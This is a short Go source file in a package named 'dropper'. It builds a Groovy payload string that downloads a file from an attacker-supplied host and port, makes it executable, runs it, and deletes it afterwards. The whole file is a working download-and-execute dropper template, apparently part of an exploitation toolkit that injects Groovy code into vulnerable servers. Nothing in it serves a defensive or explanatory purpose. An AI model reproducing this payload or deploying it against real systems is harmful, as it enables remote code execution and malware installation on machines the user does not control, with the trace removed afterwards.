package dropper
func HTTP() string {
	cmd := `def f = new File('%s');f.withOutputStream{it << new URL('http://%s:%d/%s').openStream()};`
	cmd += `f.setExecutable(true);`
	cmd += `def p = '%s'.execute();`
	cmd += `p.waitFor();`
	cmd += "f.delete();"
	return cmd
}
